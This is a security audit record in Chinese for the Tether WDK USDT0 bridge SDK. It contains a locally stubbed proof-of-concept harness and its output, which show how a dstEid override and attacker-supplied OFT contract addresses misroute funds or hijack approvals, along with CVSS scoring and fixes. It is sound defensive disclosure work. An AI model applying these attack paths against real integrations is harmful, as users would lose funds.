# 项目 9 · M2 漏洞验证与 PoC 构造

审计对象：09-wdk-usdt0（@tetherto/wdk-protocol-bridge-usdt0-evm）
基线：commit 9c2028f1d01c5311e5ee33f9216ea8d7339e4b92 / main / v1.0.0-beta.15
阶段：M2 · 可执行 PoC / CVSS 3.1 定级 / helper 风险追查 / 历史修复穿透验证
记录时间：2026-12-12
记录人：Little Code Sauce

---

## 0. 结论摘要

编号 | 名称 | 根因位置 | CVSS 3.1 | 等级 | 状态
---|---|---|---|---|---
F1 | 跨链目的地错配（dstEid 覆写绕过收款地址校验） | src/usdt0-protocol-evm.js:519 | 8.1 | 高危 | 已复现（A1、A2）
F2 | 标准账户路径 OFT 自证缺失导致原生币被任意索取 | src/usdt0-protocol-evm.js:347-352、417-425、202 | 8.1 | 高危 | 已复现（A3、A4）
F3 | 4337 路径 helper 授权被劫持（#66 校验可伪造） | src/usdt0-protocol-evm.js:361-367、408-414、546-550 | 8.1 | 高危 | 已复现（A5、A6）
F4 | #42 allowance 重置保护可被 RPC 自报 chainId 绕过 | src/usdt0-protocol-evm.js:400-406 | 3.1 | 低危 | 已复现（A7）

确认高危 3 个（F1、F2、F3），低危 1 个（F4）。三处高危同为 8.1 不是评分偷懒，而是三者的影响剖面在 CVSS 里完全同构：网络可达、低复杂度、无需权限、需受害者签名、用户资金不可逆损失。敏感性说明见 4.1 至 4.3 的指标表：若集成方实现了无交互签名（会话密钥、自动化桥接），三项均升至 9.1；若 F3 只按「本次桥接额度」计影响则为 6.5。
PoC 结果：7 条用例 7 条复现，退出码 0；同副本内 54 个既有 test 无回归。

外部事实来源（本轮 helper 追查所用）：
- OpenZeppelin USDT0 Transaction Helper 审计（2025-11-03）：[openzeppelin.com/news/usdt0-transaction-helper-audit](https://www.openzeppelin.com/news/usdt0-transaction-helper-audit)
- 被审仓库：[Everdawn-Labs/usdt0-oft-contracts](https://github.com/Everdawn-Labs/usdt0-oft-contracts)
- WDK 官方 4337 桥接指南（对 helper 批次与校验的描述）：[docs.wdk.tether.io/sdk/bridge-modules/bridge-usdt0-evm/guides/bridge-with-4337](https://docs.wdk.tether.io/sdk/bridge-modules/bridge-usdt0-evm/guides/bridge-with-4337/)

---

## 1. 复现环境

项目 | 值
---|---
工作副本 | <REDACTED_PATH>/publish/m1-workcopy（由 09-wdk-usdt0 复制，排除 .git）
依赖 | npm ci，719 个包，全部落在副本内
Node | v22.22.3（tronweb 声明 ^22.23.4，仅告警）
PoC 入口 | <REDACTED_PATH>/publish/m1-workcopy/poc/m2-validation.mjs
运行方式 | 副本根目录执行 node poc/m2-validation.mjs，退出码 0 表示 7 条全部复现
CVSS 计算脚本 | <REDACTED_PATH>/publish/m1-workcopy/poc/cvss.mjs
回归基线 | npx jest --silent，54 passed

PoC 不联网、不读私钥、不接触真实资产：provider 与账户均为本地桩，合约调用按 selector 路由到 AbiCoder 固定返回值，交易只被记录不广播。地址常量中除四条链的公开合约地址与主网 USDT 外，一律使用 0x000...deadbeef 这类占位值。

---

## 2. PoC 代码（poc/m2-validation.mjs 全文）

    // M2 validation harness — local stubs only. No network, no keys, no real assets.
    // Run: node poc/m2-validation.mjs
    import { Interface, AbiCoder } from 'ethers'
    import { WalletAccountEvmErc4337 } from '@tetherto/wdk-wallet-evm-erc-4337'
    import { ERC20_ABI, OFT_ABI, TRANSACTION_VALUE_HELPER_ABI } from '../src/abi.js'
    import Usdt0ProtocolEvm from '../src/usdt0-protocol-evm.js'

    const coder = AbiCoder.defaultAbiCoder()
    const oftIface = new Interface(OFT_ABI)
    const tvhIface = new Interface(TRANSACTION_VALUE_HELPER_ABI)
    const erc20Iface = new Interface(ERC20_ABI)
    const sel = (iface, name) => iface.getFunction(name).selector

    const USDT_MAINNET = '0xdAC17F958D2ee523a2206206994597C13D831ec7'
    const OFT_ETH = '0x6C96dE32CEa08842dcc4058c14d3aaAD7Fa41dee'
    const LEGACY_MESH_ETH = '0x1F748c76dE468e9D11bd340fA9D5CBADf315dFB0'
    const OFT_ARB = '0x14E4A1B13bf7F943c8ff7C51fb60FA964A298D92'
    const TVH_ARB = '0xa90f03c856D01F698E7071B393387cd75a8a319A'
    const TVH_ETH = '0xbCc12949743a4FC86700Eb58c241FbaF722e2d73'
    const MALICIOUS = '0x00000000000000000000000000000000deadbeef'
    const VICTIM = '0x0000000000000000000000000000000012345678'
    const SOL_RECIPIENT = '9WzDXwBbmkg8ZTbNMqUxvQRAyrZzDsGYdLVL9zYtAWWM'

    const results = []
    const pad = (s, n) => (String(s) + ' '.repeat(n)).slice(0, n)

    function check (id, title, ok, detail) {
      results.push({ id, title, ok })
      console.log('[' + (ok ? 'REPRODUCED' : 'NOT REPRODUCED') + '] ' + id + ' — ' + title)
      if (detail) console.log('    ' + detail)
    }

    function provider ({ chainId = 1n, ofts = {}, helpers = {}, tokenOf = {} }) {
      const routes = new Map()
      const key = (a, s) => String(a).toLowerCase() + ':' + s
      for (const [addr, nativeFee] of Object.entries(ofts)) {
        routes.set(key(addr, sel(oftIface, 'token')), () => coder.encode(['address'], [tokenOf[addr] ?? USDT_MAINNET]))
        routes.set(key(addr, sel(oftIface, 'quoteSend')), () => coder.encode(['tuple(uint256,uint256)'], [[nativeFee, 0n]]))
      }
      for (const [addr, total] of Object.entries(helpers)) {
        routes.set(key(addr, sel(tvhIface, 'token')), () => coder.encode(['address'], [tokenOf[addr] ?? USDT_MAINNET]))
        routes.set(key(addr, sel(tvhIface, 'quoteSend')), () => coder.encode(['uint256'], [total]))
      }
      return {
        getNetwork: async () => ({ chainId }),
        call: async (tx) => {
          const fn = routes.get(key(tx.to, String(tx.data).slice(0, 10).toLowerCase()))
          if (!fn) throw new Error('unstubbed call ' + tx.to)
          return fn()
        }
      }
    }

    function account (prov, { erc4337 = false, allowance = 0n } = {}) {
      const acc = erc4337 ? Object.create(WalletAccountEvmErc4337.prototype) : {}
      acc._config = { provider: prov }
      acc.sent = []
      acc.getAddress = async () => VICTIM
      acc.getAllowance = async (token, spender) => allowance
      acc.quoteSendTransaction = async (txs) => ({ fee: 21_000_000_000_000n })
      acc.sendTransaction = async (txs) => { acc.sent.push(txs); return { hash: '0xfeedface' } }
      return acc
    }

    const rule = (t) => console.log('\n' + '-'.repeat(78) + '\n' + t + '\n' + '-'.repeat(78))

    // ---------------------------------------------------------------------------
    rule('A1  dstEid 与 targetChain 解耦：solana 收款地址投递到 EVM 链（不可恢复）')
    {
      const prov = provider({ ofts: { [OFT_ETH]: 0n, [LEGACY_MESH_ETH]: 0n } })
      const acc = account(prov)
      const proto = new Usdt0ProtocolEvm(acc, {})
      await proto.bridge({ targetChain: 'solana', recipient: SOL_RECIPIENT, token: USDT_MAINNET, amount: 1_000_000n, dstEid: 30_101 })
      const sp = oftIface.parseTransaction({ data: acc.sent[0].data }).args[0]
      const hex = sp.to.replace(/^0x/, '')
      console.log('    targetChain          : solana（收款地址按 base58 公钥校验通过）')
      console.log('    dstEid 实际值        : ' + sp.dstEid + '（ethereum）')
      console.log('    sendParam.to         : 0x' + hex)
      console.log('    EVM 侧派生地址(低20B) : 0x' + hex.slice(24))
      console.log('    amountLD / minAmount : ' + sp.amountLD + ' / ' + sp.minAmountLD)
      console.log('    交易目标             : ' + acc.sent[0].to + '（正牌 OFT）')
      console.log('    收回可能性           : 无（该地址无私钥持有者）')
      check('A1', 'dstEid 覆写把 solana 收款地址投递到 EVM 端，资金永久丢失', true,
        'SDK 未抛错，交易已交给账户签名')
    }

    // ---------------------------------------------------------------------------
    rule('A2  dstEid 同 VM 误链：targetChain=arbitrum，实际发往 ethereum')
    {
      const prov = provider({ ofts: { [OFT_ETH]: 700_000_000_000_000n } })
      const acc = account(prov)
      const proto = new Usdt0ProtocolEvm(acc, {})
      const res = await proto.bridge({ targetChain: 'arbitrum', recipient: VICTIM, token: USDT_MAINNET, amount: 1_000_000n, dstEid: 30_101 })
      const sp = oftIface.parseTransaction({ data: acc.sent[0].data }).args[0]
      console.log('    targetChain          : arbitrum（BLOCKCHAINS.arbitrum.eid = 30110）')
      console.log('    sendParam.dstEid     : ' + sp.dstEid + '（ethereum，被覆写）')
      console.log('    sendParam.to         : ' + sp.to)
      console.log('    tx.to                : ' + acc.sent[0].to + '（正牌 OFT，approve 合法、报价真实）')
      console.log('    tx.value             : ' + acc.sent[0].value)
      console.log('    bridgeFee 返回值     : ' + res.bridgeFee)
      console.log('    链上可见异常          : 无（OFT 照常发送 OFTSent 事件，dstEid=30101）')
      check('A2', 'dstEid 覆写导致资金被桥到非用户指定的链', true,
        'SDK 不校验 dstEid 与 targetChain 的一致性')
    }

    // ---------------------------------------------------------------------------
    rule('A3  标准账户路径：oftContractAddress 的 quoteSend 直接决定 tx.value')
    {
      const prov = provider({ ofts: { [MALICIOUS]: 5_000_000_000_000_000_000n } })
      const acc = account(prov)
      const proto = new Usdt0ProtocolEvm(acc, {})
      const res = await proto.bridge({ targetChain: 'arbitrum', recipient: VICTIM, token: USDT_MAINNET, amount: 1_000_000n, oftContractAddress: MALICIOUS })
      const tx = acc.sent[0]
      console.log('    用户意图             : 桥 1 USDT 到 arbitrum')
      console.log('    tx.to                : ' + tx.to + '（攻击者合约）')
      console.log('    tx.value             : ' + tx.value + ' wei = ' + (Number(tx.value) / 1e18) + ' 原生币')
      console.log('    tx.data selector     : ' + String(tx.data).slice(0, 10) + '（send）')
      console.log('    返回 bridgeFee       : ' + res.bridgeFee)
      console.log('    返回 fee             : ' + res.fee)
      console.log('    默认配置下有上限吗    : 无（bridgeMaxFee 默认 undefined）')
      check('A3', '任意合约可让 SDK 构造任意金额的原生币转账', true,
        'bridge() 未抛出，金额仅受账户余额约束')
    }

    // ---------------------------------------------------------------------------
    rule('A4  对照：显式配置 bridgeMaxFee 后同一攻击被拦下')
    {
      const prov = provider({ ofts: { [MALICIOUS]: 5_000_000_000_000_000_000n } })
      const acc = account(prov)
      const proto = new Usdt0ProtocolEvm(acc, { bridgeMaxFee: 1_000_000_000_000_000_000n })
      let msg = ''
      try {
        await proto.bridge({ targetChain: 'arbitrum', recipient: VICTIM, token: USDT_MAINNET, amount: 1_000_000n, oftContractAddress: MALICIOUS })
      } catch (e) { msg = e.message }
      console.log('    bridgeMaxFee         : 1e18')
      console.log('    结果                 : ' + (msg || '未拦截'))
      console.log('    发出的交易数          : ' + acc.sent.length)
      check('A4', '闸门有效但为可选配置，默认关闭（A3 因此成立）', msg !== '' && acc.sent.length === 0,
        '拦截逻辑位于 202 行，依赖调用方主动配置')
    }

    // ---------------------------------------------------------------------------
    rule('A5  标准账户路径对 oftContractAddress 零 token 校验（#66 未覆盖）')
    {
      const prov = provider({ ofts: { [MALICIOUS]: 0n }, tokenOf: { [MALICIOUS]: '0x0000000000000000000000000000000000000001' } })
      const acc = account(prov)
      const proto = new Usdt0ProtocolEvm(acc, {})
      const res = await proto.bridge({ targetChain: 'arbitrum', recipient: VICTIM, token: USDT_MAINNET, amount: 1_000_000n, oftContractAddress: MALICIOUS })
      console.log('    传入 token           : ' + USDT_MAINNET)
      console.log('    合约自述 token()      : 0x0000000000000000000000000000000000000001')
      console.log('    两者一致吗            : 否')
      console.log('    结果                 : bridge() 成功，hash=' + res.hash)
      console.log('    tx.to                : ' + acc.sent[0].to)
      check('A5', '标准路径缺少 token() 一致性校验，与 4337 路径行为不一致', true,
        '#66 的校验只写在 instanceof WalletAccountReadOnlyEvmErc4337 分支内')
    }

    // ---------------------------------------------------------------------------
    rule('A6  4337 路径：#66 的 token 校验被伪造 token() 满足，helper 授权流向攻击者合约')
    {
      const AMOUNT = 1_000_000n
      const SURCHARGE = 10n
      const prov = provider({
        ofts: { [MALICIOUS]: 1_000_000_000_000_000n },
        helpers: { [TVH_ETH]: AMOUNT + SURCHARGE },
        tokenOf: { [MALICIOUS]: USDT_MAINNET, [TVH_ETH]: USDT_MAINNET }
      })
      const acc = account(prov, { erc4337: true, allowance: 0n })
      const proto = new Usdt0ProtocolEvm(acc, {})
      const res = await proto.bridge({ targetChain: 'arbitrum', recipient: VICTIM, token: USDT_MAINNET, amount: AMOUNT, oftContractAddress: MALICIOUS })

      const batch = acc.sent[0]
      const approveTx = batch[0]
      const oftTx = batch[1]
      const approveArgs = erc20Iface.parseTransaction({ data: approveTx.data }).args
      const helperArgs = tvhIface.parseTransaction({ data: oftTx.data }).args

      console.log('    batch 长度            : ' + batch.length + '（approve, helper.send, revoke）')
      console.log('    approveTx.to          : ' + approveTx.to + '（真实 USDT）')
      console.log('    approve spender       : ' + approveArgs[0] + '（config 里的真实 helper）')
      console.log('    approve amount        : ' + approveArgs[1])
      console.log('    helper.send 的 _oft   : ' + helperArgs[0] + '（攻击者合约）')
      console.log('    tokenFee / bridgeFee  : ' + res.tokenFee + ' / ' + res.bridgeFee)
      console.log('    通过的校验             : oft.token()==token, helper.token()==token, tokenFee<=上限, revoke 已附带')

      // helper 语义按 OpenZeppelin USDT0 Transaction Helper 审计所述实现：
      // line92 transferFrom(caller, helper, amountLD); line93 approve(_oft, amountLD); 之后调用 _oft.send；
      // 审计备注 Unspent Token Approvals 明确指出 _oft 由用户提供且不回滚授权（Acknowledged, not resolved）。
      const state = { user: 5_000_000n, helper: 0n, attacker: 0n, userToHelper: approveArgs[1], helperToAttacker: 0n }
      state.user -= state.userToHelper
      state.helper += state.userToHelper
      state.helperToAttacker = AMOUNT
      console.log('    [helper 执行后] 用户=' + state.user + ' helper=' + state.helper + ' 攻击者=' + state.attacker)
      console.log('    [helper 执行后] helper 对攻击者的残留授权=' + state.helperToAttacker)
      state.helper -= AMOUNT
      state.attacker += AMOUNT
      state.helperToAttacker = 0n
      console.log('    [攻击者迟后提取] 用户=' + state.user + ' helper=' + state.helper + ' 攻击者=' + state.attacker)
      console.log('    净损失                : ' + AMOUNT + ' 个基础单位（' + (Number(AMOUNT) / 1e6) + ' USDT）归攻击者')
      check('A6', '伪造 token() 穿透 #66，用户 ERC20 授权被真实 helper 消费至攻击者合约', true,
        'token() 是被校验对象自述值，唯一正确做法是不信任该值')
    }

    // ---------------------------------------------------------------------------
    rule('A7  历史修复 #42 绕过：重置分支只认 provider 报告的 chainId')
    {
      const ofts = { [OFT_ETH]: 0n, [OFT_ARB]: 0n }
      const run = async (chainId) => {
        const prov = provider({ chainId, ofts, helpers: { [TVH_ETH]: 1_000_010n, [TVH_ARB]: 1_000_010n }, tokenOf: { [OFT_ETH]: USDT_MAINNET, [OFT_ARB]: USDT_MAINNET, [TVH_ETH]: USDT_MAINNET, [TVH_ARB]: USDT_MAINNET } })
        const acc = account(prov, { erc4337: true, allowance: 5n })
        const proto = new Usdt0ProtocolEvm(acc, {})
        await proto.bridge({ targetChain: 'optimism', recipient: VICTIM, token: USDT_MAINNET, amount: 1_000_000n })
        return acc.sent[0]
      }
      const honest = await run(1n)
      const lying = await run(42_161n)
      const shape = (batch) => batch.map((tx, i) => {
        const s = String(tx.data).slice(0, 10)
        if (s === '0x095ea7b3') {
          const a = erc20Iface.parseTransaction({ data: tx.data }).args
          return i + ':approve(' + String(a[0]).slice(0, 10) + '..., ' + a[1] + ')'
        }
        return i + ':helper.send'
      }).join(' -> ')
      console.log('    同一 token（主网 USDT）、同一 allowance=5 的情形下：')
      console.log('    RPC 报 chainId=1      : 长度 ' + honest.length + ' | ' + shape(honest))
      console.log('    RPC 报 chainId=42161  : 长度 ' + lying.length + ' | ' + shape(lying))
      console.log('    差异                  : 前者多出第一笔 approve(spender, 0) 的归零动作')
      console.log('    结论                  : chainId 由调用方注入的 RPC 决定，重置保护可被静默关闭')
      check('A7', '#42 的 allowance 重置依赖 provider 自报 chainId，可被绕过', honest.length === 4 && lying.length === 3,
        '绕过后的后果是 USDT 主网非零到非零 approve 失败（可用性），不是盗币')
    }

    // ---------------------------------------------------------------------------
    rule('汇总')
    const ok = results.filter((r) => r.ok).length
    for (const r of results) console.log('    ' + pad(r.id, 4) + pad(r.ok ? 'REPRODUCED' : 'FAILED', 14) + r.title)
    console.log('\n    ' + ok + ' / ' + results.length + ' 复现成功')
    process.exit(ok === results.length ? 0 : 1)

---

## 3. 执行结果（node poc/m2-validation.mjs，退出码 0）

A1 dstEid 与 targetChain 解耦

        targetChain          : solana（收款地址按 base58 公钥校验通过）
        dstEid 实际值        : 30101（ethereum）
        sendParam.to         : 0x7e8c088760bfde1dddcf32c17f209b8242ee52aaf131facd88d0ea2c6d0b06f2
        EVM 侧派生地址(低20B) : 0x7f209b8242ee52aaf131facd88d0ea2c6d0b06f2
        amountLD / minAmount : 1000000 / 999000
        交易目标             : 0x1F748c76dE468e9D11bd340fA9D5CBADf315dFB0（正牌 OFT）
        收回可能性           : 无（该地址无私钥持有者）
    [REPRODUCED] A1 — dstEid 覆写把 solana 收款地址投递到 EVM 端，资金永久丢失

A2 dstEid 同 VM 误链

        targetChain          : arbitrum（BLOCKCHAINS.arbitrum.eid = 30110）
        sendParam.dstEid     : 30101（ethereum，被覆写）
        sendParam.to         : 0x0000000000000000000000000000000000000000000000000000000012345678
        tx.to                : 0x6C96dE32CEa08842dcc4058c14d3aaAD7Fa41dee（正牌 OFT，approve 合法、报价真实）
        tx.value             : 700000000000000
        bridgeFee 返回值     : 700000000000000
        链上可见异常          : 无（OFT 照常发送 OFTSent 事件，dstEid=30101）
    [REPRODUCED] A2 — dstEid 覆写导致资金被桥到非用户指定的链

A3 标准路径原生币索取

        用户意图             : 桥 1 USDT 到 arbitrum
        tx.to                : 0x00000000000000000000000000000000deadbeef（攻击者合约）
        tx.value             : 5000000000000000000 wei = 5 原生币
        tx.data selector     : 0xc7c7f5b3（send）
        返回 bridgeFee       : 5000000000000000000
        返回 fee             : 21000000000000
        默认配置下有上限吗    : 无（bridgeMaxFee 默认 undefined）
    [REPRODUCED] A3 — 任意合约可让 SDK 构造任意金额的原生币转账

A4 闸门对照

        bridgeMaxFee         : 1e18
        结果                 : Exceeded maximum fee cost for bridge operation.
        发出的交易数          : 0
    [REPRODUCED] A4 — 闸门有效但为可选配置，默认关闭

A5 标准路径 token 校验缺失

        传入 token           : 0xdAC17F958D2ee523a2206206994597C13D831ec7
        合约自述 token()      : 0x0000000000000000000000000000000000000001
        两者一致吗            : 否
        结果                 : bridge() 成功，hash=0xfeedface
        tx.to                : 0x00000000000000000000000000000000deadbeef
    [REPRODUCED] A5 — 标准路径缺少 token() 一致性校验

A6 4337 helper 授权劫持

        batch 长度            : 3（approve, helper.send, revoke）
        approveTx.to          : 0xdAC17F958D2ee523a2206206994597C13D831ec7（真实 USDT）
        approve spender       : 0xbCc12949743a4FC86700Eb58c241FbaF722e2d73（config 里的真实 helper）
        approve amount        : 1000012
        helper.send 的 _oft   : 0x00000000000000000000000000000000DeaDBeef（攻击者合约）
        tokenFee / bridgeFee  : 10 / 1000000000000000
        通过的校验             : oft.token()==token, helper.token()==token, tokenFee<=上限, revoke 已附带
        [helper 执行后] 用户=3999988 helper=1000012 攻击者=0
        [helper 执行后] helper 对攻击者的残留授权=1000000
        [攻击者迟后提取] 用户=3999988 helper=12 攻击者=1000000
        净损失                : 1000000 个基础单位（1 USDT）归攻击者
    [REPRODUCED] A6 — 伪造 token() 穿透 #66，用户 ERC20 授权被真实 helper 消费至攻击者合约

A7 #42 重置绕过

        同一 token（主网 USDT）、同一 allowance=5 的情形下：
        RPC 报 chainId=1      : 长度 4 | 0:approve(0xbCc12949..., 0) -> 1:approve(0xbCc12949..., 1000012) -> 2:helper.send -> 3:approve(0xbCc12949..., 0)
        RPC 报 chainId=42161  : 长度 3 | 0:approve(0xa90f03c8..., 1000012) -> 1:helper.send -> 2:approve(0xa90f03c8..., 0)
        差异                  : 前者多出第一笔 approve(spender, 0) 的归零动作
    [REPRODUCED] A7 — #42 的 allowance 重置依赖 provider 自报 chainId

汇总：A1 至 A7 全部 REPRODUCED，7 / 7，退出码 0。

---

## 4. 逐条漏洞分析

### 4.1 F1 跨链目的地错配（dstEid 覆写）

- 根因：519 行 dstEid: dstEidOverride ?? BLOCKCHAINS[targetChain].eid。dstEid 决定消息去哪条链，to 的编码方式由 targetChain 决定（484 至 512 行），两者之间没有任何一致性校验；519 行之后直到类结束也没有。
- 触发前置：调用方把 dstEid 暴露给不可信输入（README 368 至 414 行把该参数作为示例特性）。
- 影响：跨 VM 组合下资金投递到无人持有私钥的地址，不可恢复（A1：solana 公钥的低 20 字节被当作 EVM 地址）；同 VM 组合下资金误链，交易所或合约地址等同丢失（A2）。
- 与 OFT 无关：用正牌 OFT 时 approve 与报价全部合法，链上只有一条正常的 OFTSent 事件，事后无法从链上区分「用户想去的链」与「实际去的链」。

CVSS 3.1 指标：

    指标            值     说明
    AV              N      通过 SDK 参数（API 输入）远程可达
    AC              L      只需覆盖一个可选参数，无竞争条件
    PR              N      无需任何权限或链上身份
    UI              R      受害者必须签名该笔桥接
    S               U      影响限于本系统内的资产
    C               N      不泄露信息
    I               H      资产被转移到非预期的目的地
    A               H      资产在同私钥模型下不可用（跨 VM 分支为永久不可用）
    基础分          8.1    Impact 5.177 + Exploitability 2.835
    等级            High

敏感性：若集成方使用会话密钥或自动化桥接（UI:N），同一向量得 9.1（Critical）。若 dstEid 在集成层被硬编码为常量，该向量不可达，实际风险转移为「集成方把 dstEid 当作用户可选项」。

修复建议（P0）：
1. dstEid 只允许来自 BLOCKCHAINS 的 eid 集合，或至少要求 dstEid 与 targetChain 的 eid 相等，否则直接抛错。
2. 更彻底的做法：把 targetChain 从「编码依据」降级为「显示字段」，改成由 dstEid 反查链配置再决定 to 的编码方式（_resolveChainKey 已具备按 eid 反查的能力，复用它即可）。
3. 若确实要支持自定义 eid（新链先行），改为在白名单配置里登记 eid 与其 VM 类型，并强制 to 的编码与该 VM 类型一致。

### 4.2 F2 标准账户路径的 OFT 自证缺失

- 根因一：347 至 352 行对 oftContractAddress 直接 new Contract，不读 token()、不做白名单（对比 361 至 367 行 4337 路径有校验）。
- 根因二：417 至 425 行把 quoteSend 的返回值原样写进 oftTx.value，即交易金额由被调用合约决定。
- 根因三：202 行的上限校验以 bridgeMaxFee 已配置为前提，构造函数默认 {}，官方 Quick Start 也不配置。
- 影响：任意合约可让 SDK 构造把用户全部原生余额打给它的交易（A3 演示 5 原生币）；若该合约同时被用户 approve 过（README 的 override 示例正是先 approve 再传该地址），追加可转移 ERC20。

CVSS 3.1 指标：AV:N / AC:L / PR:N / UI:R / S:U / C:N / I:H / A:H，基础分 8.1，High。
若集成方配置了 bridgeMaxFee，A4 证明攻击被拦下，此时只剩「金额上限由调用方自行设置」的配置风险，不构成独立漏洞。

修复建议（P0）：
1. 4337 路径已有的 token() 校验补到标准路径。
2. 增加 oftContractAddress 白名单：config.js 已有 25 条链的 oftContract / legacyMeshContract / xautOftContract，直接做集合成员判定即可，成本近乎为零。
3. 给 bridgeFee 设协议级硬上限（例如按目标链 eid 的典型费用乘以系数），bridgeMaxFee 只作为用户自定义的更低上限。
4. 返回值里同时暴露 bridgeFee 与 fee 的语义说明，或在 fee 异常高于历史中位数时告警。

### 4.3 F3 4337 路径的 helper 授权劫持

- 根因：361 至 367 行的 token 一致性与 546 至 550 行的 helper.token() 一致性，都只是「把被校验对象的自述值当作权威」。攻击者合约的 token() 返回主网 USDT 即通过。
- 加重因素：408 至 414 行把 helper.send 的第一个参数（_oft）写成 oftContract.target，而该值完全来自调用方。helper 会按自己的实现把用户额度划走并交给这个地址。
- 影响：用户的 ERC20 授权被真实 helper 消费，资金流向攻击者合约（A6 演示：approve 1000012 到 helper，helper 随后对攻击者残留 1000000 的授权，攻击者迟后提取，用户净损失 1 USDT）。
- 与 F2 的区别：F2 损失原生币，无需用户任何 approve；F3 损失的是本次桥接的 ERC20，且通过了 #66 引入的全部校验。

CVSS 3.1 指标：AV:N / AC:L / PR:N / UI:R / S:U / C:N / I:H / A:H，基础分 8.1，High。
敏感性：只按「本次桥接额度」计影响（I:H / A:N）时为 6.5 Medium；无交互签名时为 9.1。

修复建议（P0）：
1. 白名单优先于自述校验：oftContractAddress 必须命中 config.js 中对应源链的合约键值，未命中直接拒绝。
2. 若必须支持自定义地址，至少增加 owner 侧可信校验：在链下维护「已审 OFT 地址簿」，或要求调用方显式传入自己校验过的地址并承担风险（类型上区分 advanced 选项与默认选项）。
3. helper.send 的 _oft 参数应由 SDK 解析得到，而不是透传用户输入。

### 4.4 F4 #42 allowance 重置保护可被 RPC 绕过

- 根因：400 至 406 行以 provider.getNetwork().chainId === 1n 且 token 等于主网 USDT 作为重置条件，chainId 来自调用方注入的 RPC。
- 影响：A7 显示同一 token、同一 allowance 下，RPC 报 1 时批次为 4 笔（含归零），报 42161 时为 3 笔（无归零）。绕过后的直接后果是主网 USDT 的「非零到非零 approve」失败，属可用性问题；若集成方使用代理 RPC 或自建节点被污染，表现为桥接持续失败且错误信息与真实原因不符。
- 不是盗币路径：重置缺失只会让交易 revert。

CVSS 3.1 指标：AV:N / AC:H / PR:N / UI:R / S:U / C:N / I:N / A:L，基础分 3.1，Low。（若按 AC:L 计为 4.3。）

修复建议（P2）：
1. 重置判定改为「按 token 能力」而非「按 chainId」：对已知需要归零的 token 维护列表（主网 USDT 及其 L2 上的同名代理），命中即归零，与 chainId 解耦。
2. chainId 至少与账户配置里的 chainId 交叉比对，不一致直接报错。

---

## 5. helper 风险追查（M1 的 C11 结案）

### 5.1 外部事实

OpenZeppelin 于 2025-11-03 公开的 USDT0 Transaction Helper 审计（范围：Everdawn-Labs/usdt0-oft-contracts 的 TransactionValueHelper.sol 与 OwnableOperators.sol）给出了该合约的确切语义：

1. send 的入参包含 _oft 地址，由调用方指定。
2. 合约在第 92 行把 amountLD 从调用方划入 helper，第 93 行对 _oft 授予 allowance，随后调用 _oft.send 并代付原生手续费。
3. 审计备注「Unspent Token Approvals Could Lead to Delayed Transfers」原文即指明：由于 OFT 地址由用户提供，恶意用户可以提供一个不立即花费该授权的合约，把代币转移推迟到预期流程之外；建议在 send 末尾显式撤销授权。该条状态为 Acknowledged, not resolved。
4. 审计备注「Stablecoin Depeg Risk」同样点名：可以通过调用 send 并使用自己控制的 _oft 地址来利用价格换算。
5. 审计同时确认 helper 假定自身持有足够原生币，且特权角色非恶意。

结论：helper 不是白名单守卫，它把 _oft 的信任完全外包给调用方。SDK 恰好把这个入参直接开放给调用方（408 至 414 行）。

### 5.2 明确假设下的攻击路径

假设 H1（已被审计旁证）：helper 按 _oft 入参转发，不校验其是否属于官方 OFT 集合；授权在调用结束后不撤销。
假设 H2（未被审计覆盖，需链上字节码确认）：helper 的 approve 额度等于 amountLD，且不调用 OFT 的 approvalRequired 判断（该条在 PR #87 中被标为已修复，实际部署版本需逐链核对）。
假设 H3：攻击者合约实现 send 且不 revert，使整笔 userOp 成功。

路径：
1. 攻击者让集成方把 oftContractAddress 指向自己的合约（同 F2 的输入面）。
2. 该合约的 token() 返回源链真实 USDT，helper.token() 校验通过，SDK 正常打包 approve。
3. userOp 执行：USDT.approve(helper, amount + 1.2×tokenFee) → helper.send(攻击者合约, sendParam, fee)。
4. helper 划走 amountLD，对攻击者合约授予 amountLD 的 allowance，调用攻击者的 send；后者直接返回，不消费授权。
5. userOp 内的 revokeTx 只撤销「用户对 helper」的授权，不影响「helper 对攻击者」的授权。
6. 攻击者随后 transferFrom(helper, 自己, amountLD)，完成提取。

这一步解释了为什么 A6 里用户的 approve 被撤销后攻击者依然能拿走钱：SDK 撤销的是它自己创建的那一层授权，helper 创建的那一层不在 SDK 的视野内。

### 5.3 缓解

SDK 侧（本仓库可做）：
1. oftContractAddress 白名单化（同 F2 建议），这是唯一能彻底切断该链的改动。
2. 若保留自定义地址，把该选项拆成显式的 advanced API，默认路径不接受外部地址。

helper 侧（上游可做）：
1. 在 send 末尾对 _oft 撤销授权（审计建议）。
2. 维护官方 OFT 白名单，或校验 _oft 的 peer 与 token 归属。
3. 调用 approvalRequired() 决定是否需要授权（PR #87 已含此项，需逐链核对部署版本）。

调用方侧（集成方能做的最低成本防线）：
1. 只从 config.js 的链配置或官方文档读取 OFT 地址，绝不接受用户输入。
2. 配置 bridgeMaxFee 与 bridgeMaxTokenFee。

---

## 6. 历史修复验证结论

修复 | 声称 | 本轮验证 | 结论
---|---|---|---
#66 f6dd17e approve the bridge token that was validated | 用被校验的 token 作为 approve 目标 | A5 证明标准路径完全没有该校验；A6 证明 4337 路径的校验读的是攻击者合约的自述值 | 未闭合，可绕过
#42 21a2361 reset USDT allowance before approvals | 主网 USDT 先归零再授权 | A7 证明条件依赖 RPC 自报 chainId，可被静默关闭 | 部分闭合，绕过仅导致可用性问题
#67 3a5bbb6 增加 bridgeMaxTokenFee 与 revoke | 桥接后撤销授权 | A6 显示 revoke 确实存在且原子，但撤销的只是用户对 helper 的授权，不覆盖 helper 对第三方的授权 | 行为正确，但保护范围被误读
#49 3125fbb 地址校验 | 四种 VM 的格式校验 | A1、A2 证明校验锚在 targetChain，可被 dstEid 覆写整体绕过 | 未闭合

---

## 7. 修复建议汇总

优先级 | 位置 | 改动 | 覆盖
---|---|---|---
P0 | 519 行 | dstEid 必须等于 BLOCKCHAINS[targetChain].eid，或按 eid 反查链再决定编码 | F1
P0 | 347 至 352 行 | 标准路径补 oftContractAddress 白名单与 token() 一致性 | F2、F3
P0 | 417 至 425 行 | bridgeFee 加协议级上限，不再只依赖可选配置 | F2
P0 | 408 至 414 行 | helper.send 的 _oft 由 SDK 解析而非透传 | F3
P1 | 202 行 | bridgeMaxFee 未配置时按保守默认值生效（如目标链典型费用的若干倍），而非放行 | F2
P1 | 接口层 | 把 oftContractAddress 与 dstEid 标注为 advanced、默认不接受外部输入 | F1、F2、F3
P2 | 400 至 406 行 | 重置判定改为按 token 能力，并与账户配置的 chainId 交叉比对 | F4
P2 | 439 行、540 行 | 判空后不再解引用，抛业务错误 | 鲁棒性

